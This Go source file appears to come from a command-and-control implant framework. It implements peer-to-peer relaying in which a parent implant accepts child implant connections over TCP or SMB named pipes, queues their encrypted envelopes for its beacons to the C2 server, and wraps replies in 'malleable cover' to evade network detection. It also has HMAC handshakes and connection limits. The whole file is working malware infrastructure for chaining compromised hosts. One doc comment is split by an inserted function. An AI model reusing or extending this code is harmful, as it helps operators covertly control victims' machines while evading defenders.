//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"strings"
	"sync"
	"time"

	"github.com/r0si/zshell/pkg/protocol"
)

// p2pCleanupStaleChildren prunes child UUIDs/results/tasks not seen in 10 minutes.
func p2pCleanupStaleChildren() {
	for {
		time.Sleep(5 * time.Minute)
		p2pRelayMu.Lock()
		cutoff := time.Now().Add(-10 * time.Minute)
		keep := make([]string, 0, len(p2pChildUUIDs))
		for _, uuid := range p2pChildUUIDs {
			if last, ok := p2pChildLastSeen[uuid]; ok && last.After(cutoff) {
				keep = append(keep, uuid)
			} else {
				delete(p2pChildResults, uuid)
				delete(p2pChildAcks, uuid)
				delete(p2pChildTasks, uuid)
				delete(p2pChildLastSeen, uuid)
				delete(p2pChildFrames, uuid)
				delete(p2pChildReplies, uuid)
			}
		}
		p2pChildUUIDs = keep
		p2pRelayMu.Unlock()
	}
}

// p2pEnvelopeUUID extracts the agent UUID from an opaque v2 envelope JSON.
// Only used server-side-independent routing on the parent; the envelope
// itself is never parsed for content on the relay path.
func p2pEnvelopeUUID(body []byte) string {
	var head struct {
		UUID string `json:"uuid"`
	}
	if err := json.Unmarshal(body, &head); err != nil {
		return ""
	}
	return head.UUID
}

// maxP2PChildren bounds the number of distinct child agents a parent will
// relay for at once, preventing a flood of (spoofable) child connections from
// exhausting parent memory.
const maxP2PChildren = 256

// p2pConnLimits bounds inbound P2P relay connections to resist slot-exhaustion
// and relay/reflector abuse from a single source (B3). The relay path has
// opt-in mutual authentication via p2pServerAuth/p2pClientAuth: when
// P2PSharedSecret is stamped into both the parent and child implants, every
// relay connection must prove knowledge of that key (HMAC challenge) before any
// envelope is accepted. With no shared secret configured (legacy mode) the relay
// relies on connection limiting as the only defense-in-depth control.
const (
	p2pMaxTotalConns = 256
	p2pMaxConnsPerIP = 32
)

// p2pSharedKey returns the raw P2P shared key, or nil when auth is disabled
// (P2PSharedSecret empty). The secret is base64-decoded; a wrong size is treated
// as disabled so a misconfiguration degrades to "no auth" rather than crashing.
func p2pSharedKey() []byte {
	if P2PSharedSecret == "" {
		return nil
	}
	b, err := base64.StdEncoding.DecodeString(P2PSharedSecret)
	if err != nil || len(b) == 0 {
		return nil
	}
	return b
}

// hmacSum returns HMAC-SHA256(keyed with key) over msg.
func hmacSum(msg, key []byte) []byte {
	m := hmac.New(sha256.New, key)
	m.Write(msg)
	return m.Sum(nil)
}

// p2pServerAuth performs the parent (server) side of the optional P2P mutual
// auth handshake. It is a no-op returning true when no shared key is configured
// (backward compatible). Otherwise it issues a random nonce and verifies the
// child's HMAC-SHA256(nonce, key). A short deadline bounds the exchange so a
// non-cooperative peer cannot hang the connection slot. Caller must close conn
// on a false return.
func p2pServerAuth(conn net.Conn) bool {
	key := p2pSharedKey()
	if key == nil {
		return true
	}
	_ = conn.SetDeadline(time.Now().Add(10 * time.Second))
	defer conn.SetDeadline(time.Time{})

	var nonce [32]byte
	if _, err := rand.Read(nonce[:]); err != nil {
		return false
	}
	if _, err := conn.Write(nonce[:]); err != nil {
		return false
	}
	var mac [32]byte
	if _, err := io.ReadFull(conn, mac[:]); err != nil {
		return false
	}
	want := hmacSum(nonce[:], key)
	return hmac.Equal(want, mac[:])
}

// p2pClientAuth performs the child (client) side of the optional P2P mutual
// auth handshake. No-op returning true when no shared key is configured. It
// reads the parent's nonce and replies with HMAC-SHA256(nonce, key).
func p2pClientAuth(conn net.Conn) bool {
	key := p2pSharedKey()
	if key == nil {
		return true
	}
	_ = conn.SetDeadline(time.Now().Add(10 * time.Second))
	defer conn.SetDeadline(time.Time{})

	var nonce [32]byte
	if _, err := io.ReadFull(conn, nonce[:]); err != nil {
		return false
	}
	mac := hmacSum(nonce[:], key)
	if _, err := conn.Write(mac[:]); err != nil {
		return false
	}
	return true
}

var (
	p2pConnLimiterMu sync.Mutex
	p2pConnTotal     int
	p2pConnByIP      = map[string]int{}
)

// p2pConnKey derives a stable per-source key from a relay connection's remote
// address. Named-pipe/SMB peers may not expose a network address; we fall back
// to a constant so they share the global (but not per-IP) budget.
func p2pConnKey(conn net.Conn) string {
	if conn == nil {
		return "unknown"
	}
	addr := conn.RemoteAddr()
	if addr == nil {
		return "local"
	}
	h, _, err := net.SplitHostPort(addr.String())
	if err != nil || h == "" {
		return "local"
	}
	return h
}

// p2pAcceptConn registers an inbound relay connection; it returns false (and the
// caller must close) when the global or per-source connection budget is reached.
func p2pAcceptConn(conn net.Conn) bool {
	key := p2pConnKey(conn)
	p2pConnLimiterMu.Lock()
	defer p2pConnLimiterMu.Unlock()
	if p2pConnTotal >= p2pMaxTotalConns {
		return false
	}
	if p2pConnByIP[key] >= p2pMaxConnsPerIP {
		return false
	}
	p2pConnTotal++
	p2pConnByIP[key]++
	return true
}

// p2pEndConn releases a connection's budget slot.
func p2pEndConn(conn net.Conn) {
	key := p2pConnKey(conn)
	p2pConnLimiterMu.Lock()
	defer p2pConnLimiterMu.Unlock()
	if p2pConnTotal > 0 {
		p2pConnTotal--
	}
	if p2pConnByIP[key] > 0 {
		p2pConnByIP[key]--
		if p2pConnByIP[key] == 0 {
			delete(p2pConnByIP, key)
		}
	}
}

// p2p claim state: binds each child connection to the first child UUID it
// claims. The first connection to claim a UUID wins; a second connection
// claiming the same (or any) UUID is rejected. This stops a hostile/forged
// peer from opening many connections that all impersonate one victim's relay
// slot and poison its queue, and bounds total relayed children.
var (
	p2pClaimMu    sync.Mutex
	p2pConnChild  = map[any]string{} // connection → claimed child UUID
	p2pChildOwner = map[string]any{} // child UUID → owning connection
)

func p2pClaimChild(conn any, childID string) bool {
	p2pClaimMu.Lock()
	defer p2pClaimMu.Unlock()
	if claimed, ok := p2pConnChild[conn]; ok {
		// Already bound to this connection: only accept its claimed UUID.
		return claimed == childID
	}
	if owner, ok := p2pChildOwner[childID]; ok && owner != conn {
		return false // UUID already claimed by another connection
	}
	if len(p2pChildOwner) >= maxP2PChildren {
		return false
	}
	p2pConnChild[conn] = childID
	p2pChildOwner[childID] = conn
	return true
}

func p2pReleaseChild(conn any) {
	p2pClaimMu.Lock()
	defer p2pClaimMu.Unlock()
	if id, ok := p2pConnChild[conn]; ok {
		if p2pChildOwner[id] == conn {
			delete(p2pChildOwner, id)
		}
		delete(p2pConnChild, conn)
	}
}

// p2pQueueChildFrame records an opaque child envelope for forwarding to the
// C2 server on the next parent beacon. Returns false for malformed input.
func p2pQueueChildFrame(childID string, envelope []byte) bool {
	if childID == "" || len(envelope) == 0 {
		return false
	}
	p2pRelayMu.Lock()
	defer p2pRelayMu.Unlock()
	isNew := true
	for _, uuid := range p2pChildUUIDs {
		if uuid == childID {
			isNew = false
			break
		}
	}
	if isNew {
		p2pChildUUIDs = append(p2pChildUUIDs, childID)
	}
	p2pChildLastSeen[childID] = time.Now()
	// Bound the per-child relay queue so a hostile or chatty child cannot grow
	// memory without bound. The oldest envelope is dropped when full.
	frames := p2pChildFrames[childID]
	if len(frames) >= maxP2PChildFrames {
		frames = frames[1:]
	}
	if len(envelope) <= maxP2PChildFrameBytes {
		p2pChildFrames[childID] = append(frames, envelope)
	} else if Debug {
		fmt.Printf("[!] dropping oversized p2p child frame from %s (size=%d)\n", childID, len(envelope))
	}
	inFastMode.Store(true)
	select {
	case beaconWake <- struct{}{}:
	default:
	}
	return true
}

// p2pDrainChildFrames returns all queued child envelopes and clears the
// queue. Called once per parent beacon when building the request body.
func p2pDrainChildFrames() []protocol.RelayedFrame {
	p2pRelayMu.Lock()
	defer p2pRelayMu.Unlock()
	var out []protocol.RelayedFrame
	for _, childID := range p2pChildUUIDs {
		frames := p2pChildFrames[childID]
		if len(frames) == 0 {
			continue
		}
		for _, env := range frames {
			out = append(out, protocol.RelayedFrame{AgentID: childID, Envelope: env})
		}
		p2pChildFrames[childID] = nil
	}
	return out
}

// p2pRequeueChildFrames restores a drained relay batch after transport or
// server persistence failure. The same per-child bounds as the live queue
// p2pChildKnownLocked reports whether the child is already tracked. It is the
// go1.20-clean replacement for slices.Contains: the Win7 build uses a legacy
// toolchain that predates the slices package.
func p2pChildKnownLocked(agentID string) bool {
	for _, known := range p2pChildUUIDs {
		if known == agentID {
			return true
		}
	}
	return false
}

// apply; requeue order preserves the original wire order.
func p2pRequeueChildFrames(frames []protocol.RelayedFrame) {
	if len(frames) == 0 {
		return
	}
	p2pRelayMu.Lock()
	defer p2pRelayMu.Unlock()
	for _, frame := range frames {
		if frame.AgentID == "" || len(frame.Envelope) == 0 {
			continue
		}
		if !p2pChildKnownLocked(frame.AgentID) {
			p2pChildUUIDs = append(p2pChildUUIDs, frame.AgentID)
		}
		queue := p2pChildFrames[frame.AgentID]
		if len(frame.Envelope) <= maxP2PChildFrameBytes {
			if len(queue) >= maxP2PChildFrames {
				queue = queue[1:]
			}
			p2pChildFrames[frame.AgentID] = append(queue, frame.Envelope)
		}
	}
}

// p2pDeliverChildReplies stores per-child response envelopes so pending
// child sockets waiting on p2pWaitChildReply can pick their reply up.
func p2pDeliverChildReplies(replies []protocol.RelayedReply) {
	if len(replies) == 0 {
		return
	}
	p2pRelayMu.Lock()
	defer p2pRelayMu.Unlock()
	for _, r := range replies {
		p2pChildReplies[r.AgentID] = append(p2pChildReplies[r.AgentID], r.Envelope)
	}
}

// p2pTakeChildReply pops the oldest queued reply for a child.
func p2pTakeChildReply(childID string) []byte {
	p2pRelayMu.Lock()
	defer p2pRelayMu.Unlock()
	q := p2pChildReplies[childID]
	if len(q) == 0 {
		return nil
	}
	reply := q[0]
	p2pChildReplies[childID] = q[1:]
	return reply
}

// p2pRelayTimeout is how long a child socket waits for the parent's beacon
// round-trip before giving up. Must exceed the parent's worst-case beacon
// interval plus margin (parent wakes on beaconWake + fast mode).
const p2pRelayTimeout = 90 * time.Second

// p2pHandleChild processes one child connection. The child sends an opaque
// v2 envelope; the parent queues it for the next beacon to the server and
// returns the server's encrypted reply envelope verbatim — the parent never
// sees the child's plaintext.
func p2pHandleChild(conn net.Conn) {
	defer conn.Close()
	// Enforce per-source/global connection budgets before spending any relay
	// state on this peer (B3).
	if !p2pAcceptConn(conn) {
		if Debug {
			fmt.Printf("[!] p2p: rejected inbound relay connection from %s (connection budget exhausted)\n", p2pConnKey(conn))
		}
		return
	}
	defer p2pEndConn(conn)
	// Optional mutual-auth handshake (E2). When P2PSharedSecret is configured
	// on both peers, a child that cannot prove the key is dropped before it can
	// queue any envelope — closing the "no mutual authentication" gap.
	if !p2pServerAuth(conn) {
		if Debug {
			fmt.Printf("[!] p2p: rejected inbound relay connection from %s (auth failed)\n", p2pConnKey(conn))
		}
		return
	}
	// Cover the whole relay round-trip: read + queue + server beacon + reply.
	conn.SetDeadline(time.Now().Add(p2pRelayTimeout + 30*time.Second))

	body, err := readBeaconFrame(conn)
	if err != nil {
		return
	}

	childID := p2pEnvelopeUUID(body)
	if childID == "" {
		return
	}

	// Bind this connection to the claimed child UUID; reject if another
	// connection already owns it or the relay is at capacity.
	if !p2pClaimChild(conn, childID) {
		if Debug {
			fmt.Printf("[!] p2p: rejected child connection claiming %s (owned by another conn or at capacity)\n", childID)
		}
		return
	}
	defer p2pReleaseChild(conn)

	// Queue the envelope for the next parent beacon.
	if !p2pQueueChildFrame(childID, body) {
		return
	}

	// Wait for the server's opaque reply envelope (delivered after the next
	// parent beacon response). The page deadline covers one beacon cycle;
	// if the parent is mid-beacon the reply is usually already queued.
	deadline := time.Now().Add(p2pRelayTimeout)
	for time.Now().Before(deadline) {
		if reply := p2pTakeChildReply(childID); reply != nil {
			conn.SetDeadline(time.Now().Add(10 * time.Second))
			// Same malleable cover as the HTTP transport so the raw P2P link
			// is not distinguishable by an un-wrapped envelope (I2). The child
			// strips these bytes on read.
			reply = wrapMalleableResponse(reply)
			if err := writeBeaconFrame(conn, reply); err != nil && Debug {
				fmt.Printf("[!] p2p: reply write failed: %v\n", err)
			}
			return
		}
		time.Sleep(100 * time.Millisecond)
	}
}

// sendP2PBeacon sends beacon request to parent agent via TCP or Named Pipe
func sendP2PBeacon(body []byte) []byte {
	if strings.HasPrefix(P2PParent, "pipe://") {
		return sendP2PSMBBeacon(body)
	}
	return sendP2PTCPBeacon(body)
}

func sendP2PTCPBeacon(body []byte) []byte {
	addr := strings.TrimPrefix(P2PParent, "tcp://")
	conn, err := net.DialTimeout("tcp", addr, 10*time.Second)
	if err != nil {
		if Debug {
			fmt.Printf("[!] P2P TCP dial to %s failed: %v\n", addr, err)
		}
		return nil
	}
	defer conn.Close()

	// Optional mutual-auth handshake (E2) before sending the envelope.
	if !p2pClientAuth(conn) {
		return nil
	}
	// p2pClientAuth resets deadlines when it runs; set the I/O deadline after
	// it so the whole envelope exchange is bounded even if the parent stalls.
	conn.SetDeadline(time.Now().Add(30 * time.Second))

	if err := writeBeaconFrame(conn, body); err != nil {
		return nil
	}
	rbuf, err := readBeaconFrame(conn)
	if err != nil {
		return nil
	}
	// Strip any malleable cover the parent wrapped around the raw frame.
	return stripMalleableWrapping(rbuf)
}

// p2pParentListen accepts child agent connections in a loop
func p2pParentListen() {
	if P2PMode == "smb" {
		p2pListenSMB()
	} else if P2PMode == "tcp" {
		p2pListenTCP()
	}
}

func p2pListenTCP() {
	ln, err := net.Listen("tcp", P2PListenAddr)
	if err != nil {
		if Debug {
			fmt.Printf("[!] P2P TCP listen on %s failed: %v\n", P2PListenAddr, err)
		}
		return
	}
	defer ln.Close()
	for {
		conn, err := ln.Accept()
		if err != nil {
			continue
		}
		go p2pHandleChild(conn)
	}
}
